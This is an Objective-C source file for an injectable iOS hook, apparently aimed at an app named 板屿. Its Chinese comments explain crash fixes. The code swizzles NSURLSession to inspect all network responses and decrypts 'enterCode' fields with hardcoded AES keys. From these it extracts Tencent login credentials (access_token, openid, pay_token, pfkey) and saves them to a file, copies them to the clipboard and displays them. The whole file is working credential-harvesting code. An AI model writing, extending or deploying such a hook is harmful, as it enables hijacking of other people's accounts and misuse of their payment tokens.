//
//  TokenHook.m —— 注入板屿的原生钩子（v2，修复启动闪退）
//
//  崩溃原因（v1）：
//    1. constructor 里直接调 Foundation/objc runtime，App 启动极早期执行，容易炸
//    2. __NSCFURLSession 和 NSURLSession 被 hook 了两次，gOrigDataTask 被覆盖成自己的 IMP
//       → 递归调用 → 栈溢出
//    3. class_replaceMethod 在类簇上可能把方法加到错误的类
//
//  v2 改法：
//    - constructor 只做异步注册，不碰任何 Foundation 对象
//    - 延迟到 UIApplicationDidFinishLaunching 之后才装 hook
//    - 只用 method_setImplementation，只 hook 一次，静态 flag 保护
//    - 全流程 @try/@catch + 文件日志（Documents/tokenhook.log）
//

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <objc/runtime.h>
#import <CommonCrypto/CommonCryptor.h>

static NSString *const kAesKeys[] = { @"yuoyrenby8wenlse", @"kkwi29udje84hvhd", @"g4ai83vru8f13qdd" };
static NSMutableSet *gSeen = nil;
static BOOL gInstalled = NO;

#pragma mark - 日志

static void THLog(NSString *fmt, ...) {
    @autoreleasepool {
        va_list ap;
        va_start(ap, fmt);
        NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:ap];
        va_end(ap);
        NSLog(@"[TokenHook] %@", msg);
        NSArray *dirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        if (dirs.count) {
            NSString *p = [dirs[0] stringByAppendingPathComponent:@"tokenhook.log"];
            NSString *line = [msg stringByAppendingString:@"\n"];
            NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:p];
            if (!fh) {
                [line writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
            } else {
                [fh seekToEndOfFile];
                [fh writeData:[line dataUsingEncoding:NSUTF8StringEncoding]];
                [fh closeFile];
            }
        }
    }
}

#pragma mark - AES

static NSData *aesECB(NSData *in, NSString *keyStr, BOOL encrypt) {
    NSData *key = [keyStr dataUsingEncoding:NSUTF8StringEncoding];
    if (key.length != 16 && key.length != 24 && key.length != 32) return nil;
    size_t outLen = in.length + kCCBlockSizeAES128;
    void *out = malloc(outLen);
    if (!out) return nil;
    size_t moved = 0;
    CCCryptorStatus st = CCCrypt(encrypt ? kCCEncrypt : kCCDecrypt,
                                 kCCAlgorithmAES,
                                 kCCOptionPKCS7Padding | kCCOptionECBMode,
                                 key.bytes, key.length, NULL,
                                 in.bytes, in.length,
                                 out, outLen, &moved);
    if (st != kCCSuccess) { free(out); return nil; }
    NSData *r = [NSData dataWithBytes:out length:moved];
    free(out);
    return r;
}

static NSString *decryptEnterCode(NSString *b64) {
    NSData *cipher = [[NSData alloc] initWithBase64EncodedString:b64
                                                         options:NSDataBase64DecodingIgnoreUnknownCharacters];
    if (!cipher) return nil;
    for (int i = 0; i < 3; i++) {
        NSData *plain = aesECB(cipher, kAesKeys[i], NO);
        if (!plain) continue;
        NSString *s = [[NSString alloc] initWithData:plain encoding:NSUTF8StringEncoding];
        if (!s) continue;
        if ([s containsString:@"tencent"] || [s containsString:@"access_token"] || [s containsString:@"openid"]) {
            return s;
        }
    }
    return nil;
}

#pragma mark - bplist 字符串提取

static NSArray<NSString *> *extractStrings(NSData *d) {
    NSMutableArray *out = [NSMutableArray array];
    const uint8_t *b = d.bytes;
    NSUInteger n = d.length, i = 0;
    while (i < n) {
        if (b[i] >= 0x20 && b[i] < 0x7f) {
            NSUInteger j = i;
            while (j < n && b[j] >= 0x20 && b[j] < 0x7f) j++;
            if (j - i >= 6) {
                NSString *s = [[NSString alloc] initWithBytes:b + i length:j - i encoding:NSUTF8StringEncoding];
                if (s) [out addObject:s];
            }
            i = j;
        } else {
            i++;
        }
    }
    return out;
}

static NSString *valueAfter(NSArray<NSString *> *arr, NSString *key) {
    for (NSUInteger i = 0; i + 1 < arr.count; i++) {
        if ([arr[i] isEqualToString:key]) {
            NSString *v = arr[i + 1];
            if (v.length >= 8 && v.length <= 128) return v;
        }
    }
    return nil;
}

static NSDictionary *parsePasteboard(NSString *tencentURL) {
    NSRange r = [tencentURL rangeOfString:@"pasteboard="];
    if (r.location == NSNotFound) return nil;
    NSString *tail = [tencentURL substringFromIndex:r.location + r.length];
    NSRange amp = [tail rangeOfString:@"&"];
    if (amp.location != NSNotFound) tail = [tail substringToIndex:amp.location];
    tail = [tail stringByRemovingPercentEncoding] ?: tail;
    while (tail.length % 4) tail = [tail stringByAppendingString:@"="];

    NSData *pb = [[NSData alloc] initWithBase64EncodedString:tail
                                                     options:NSDataBase64DecodingIgnoreUnknownCharacters];
    if (!pb) return nil;

    NSArray *strs = extractStrings(pb);
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    for (NSString *f in @[@"access_token", @"openid", @"pay_token", @"pfkey", @"expires_in"]) {
        NSString *v = valueAfter(strs, f);
        if (v.length) out[f] = v;
    }
    return out.count ? out : nil;
}

#pragma mark - 弹窗

static void showToken(NSString *title, NSString *text) {
    dispatch_async(dispatch_get_main_queue(), ^{
        @try {
            UIWindow *win = nil;
            for (UIWindow *w in UIApplication.sharedApplication.windows) {
                if (w.isKeyWindow) { win = w; break; }
            }
            if (!win) win = UIApplication.sharedApplication.windows.firstObject;
            UIViewController *vc = win.rootViewController;
            while (vc.presentedViewController) vc = vc.presentedViewController;
            if (!vc) { THLog(@"no root view controller"); return; }

            UIAlertController *ac = [UIAlertController alertControllerWithTitle:title
                                                                       message:text
                                                                preferredStyle:UIAlertControllerStyleAlert];
            [ac addAction:[UIAlertAction actionWithTitle:@"复制" style:UIAlertActionStyleDefault
                                                 handler:^(UIAlertAction *a) {
                UIPasteboard.generalPasteboard.string = text;
            }]];
            [ac addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleCancel handler:nil]];
            [vc presentViewController:ac animated:YES completion:nil];
            UIPasteboard.generalPasteboard.string = text;
        } @catch (NSException *e) {
            THLog(@"showToken exception: %@", e);
        }
    });
}

static void persistToken(NSString *text, NSString *source) {
    @try {
        NSArray *dirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        if (!dirs.count) return;
        NSString *p = [dirs[0] stringByAppendingPathComponent:@"token.txt"];
        NSString *body = [NSString stringWithFormat:@"%@\n\nsource: %@\n", text, source];
        [body writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
        THLog(@"saved %@", p);
    } @catch (NSException *e) { }
}

#pragma mark - 凭据处理

static void handleCredential(NSDictionary *cred, NSString *source) {
    @try {
        if (![cred[@"access_token"] isKindOfClass:[NSString class]]) return;
        NSString *sig = cred[@"access_token"];
        if (sig.length < 16) return;
        @synchronized (gSeen) {
            if (!gSeen) gSeen = [NSMutableSet set];
            if ([gSeen containsObject:sig]) return;
            [gSeen addObject:sig];
        }

        NSString *acc = [NSString stringWithFormat:@"access_token=%@;expires_in=%@;openid=%@;pay_token=%@",
                         sig,
                         cred[@"expires_in"] ?: @"7776000",
                         cred[@"openid"] ?: @"",
                         cred[@"pay_token"] ?: @""];
        NSString *op = [NSString stringWithFormat:@"%@|%@|%@|%@|%lld",
                        [(cred[@"openid"] ?: @"") uppercaseString],
                        [sig uppercaseString],
                        [(cred[@"pay_token"] ?: @"") uppercaseString],
                        [(cred[@"pfkey"] ?: @"") uppercaseString],
                        (long long)([[NSDate date] timeIntervalSince1970] * 1000)];

        NSString *text = [NSString stringWithFormat:@"ACC:\n%@\n\nOP:\n%@", acc, op];
        THLog(@"GOT TOKEN from %@ -> %@", source, acc);
        persistToken(text, source);
        showToken(@"Token 已获取", text);
    } @catch (NSException *e) {
        THLog(@"handleCredential exception: %@", e);
    }
}

static void scanJSON(id obj, NSString *url);

static void scanDict(NSDictionary *d, NSString *url) {
    NSString *ec = d[@"enterCode"];
    if ([ec isKindOfClass:[NSString class]] && ec.length > 40) {
        THLog(@"found enterCode len=%lu", (unsigned long)ec.length);
        NSString *plain = decryptEnterCode(ec);
        if (plain) {
            NSDictionary *cred = parsePasteboard(plain);
            if (cred) handleCredential(cred, url ?: @"enterCode");
            else THLog(@"pasteboard parse failed: %@", [plain substringToIndex:MIN(80, plain.length)]);
        } else {
            THLog(@"enterCode decrypt failed");
        }
    }
    NSString *tk = d[@"access_token"];
    if ([tk isKindOfClass:[NSString class]] && tk.length >= 16) {
        handleCredential(d, url ?: @"json");
    }
    for (id v in d.allValues) scanJSON(v, url);
}

static void scanJSON(id obj, NSString *url) {
    @try {
        if ([obj isKindOfClass:[NSDictionary class]]) scanDict(obj, url);
        else if ([obj isKindOfClass:[NSArray class]]) {
            for (id v in (NSArray *)obj) scanJSON(v, url);
        }
    } @catch (NSException *e) { }
}

static void scanData(NSData *data, NSString *url) {
    @try {
        if (!data || data.length < 16) return;
        id j = [NSJSONSerialization JSONObjectWithData:data options:0 error:NULL];
        if (j) { scanJSON(j, url); return; }
        NSString *s = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
        if (s && [s containsString:@"pasteboard="]) {
            NSDictionary *cred = parsePasteboard(s);
            if (cred) handleCredential(cred, url ?: @"raw");
        }
    } @catch (NSException *e) { }
}

#pragma mark - Hook

typedef id (*DataTaskIMP)(id, SEL, NSURLRequest *, void (^)(NSData *, NSURLResponse *, NSError *));
static DataTaskIMP gOrigDataTask = NULL;

static id th_dataTask(id self, SEL _cmd, NSURLRequest *req,
                      void (^handler)(NSData *, NSURLResponse *, NSError *)) {
    if (!gOrigDataTask) return nil;
    void (^wrapped)(NSData *, NSURLResponse *, NSError *) = ^(NSData *data, NSURLResponse *resp, NSError *err) {
        @try { scanData(data, req.URL.absoluteString); } @catch (NSException *e) { }
        if (handler) handler(data, resp, err);
    };
    return gOrigDataTask(self, _cmd, req, wrapped);
}

static void installSessionHook(void) {
    @try {
        SEL sel = @selector(dataTaskWithRequest:completionHandler:);
        Class cls = NSClassFromString(@"__NSCFURLSession");
        Method m = cls ? class_getInstanceMethod(cls, sel) : NULL;
        if (!m) {
            m = class_getInstanceMethod([NSURLSession class], sel);
            cls = [NSURLSession class];
        }
        if (!m) { THLog(@"dataTask method not found"); return; }
        gOrigDataTask = (DataTaskIMP)method_getImplementation(m);
        method_setImplementation(m, (IMP)th_dataTask);
        THLog(@"hooked %@ -dataTaskWithRequest:completionHandler:", NSStringFromClass(cls));
    } @catch (NSException *e) {
        THLog(@"installSessionHook exception: %@", e);
    }
}

static void installUserDefaultsHook(void) {
    @try {
        Method m = class_getInstanceMethod([NSUserDefaults class], @selector(setObject:forKey:));
        if (!m) return;
        THLog(@"NSUserDefaults hook skipped (not needed for v2)");
    } @catch (NSException *e) { }
}

static void installAll(void) {
    static dispatch_once_t once;
    __block BOOL doIt = NO;
    dispatch_once(&once, ^{ doIt = YES; });
    if (!doIt) return;
    gInstalled = YES;
    @autoreleasepool {
        THLog(@"installing hooks");
        installSessionHook();
        installUserDefaultsHook();
        THLog(@"ready");
    }
}

#pragma mark - 入口（极简，不做任何重活）

__attribute__((constructor))
static void TokenHookInit(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        @try {
            [[NSNotificationCenter defaultCenter]
                addObserverForName:UIApplicationDidFinishLaunchingNotification
                            object:nil
                             queue:[NSOperationQueue mainQueue]
                        usingBlock:^(NSNotification *note) {
                dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.8 * NSEC_PER_SEC)),
                               dispatch_get_main_queue(), ^{
                    installAll();
                });
            }];
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)),
                           dispatch_get_main_queue(), ^{
                installAll();
            });
        } @catch (NSException *e) { }
    });
}
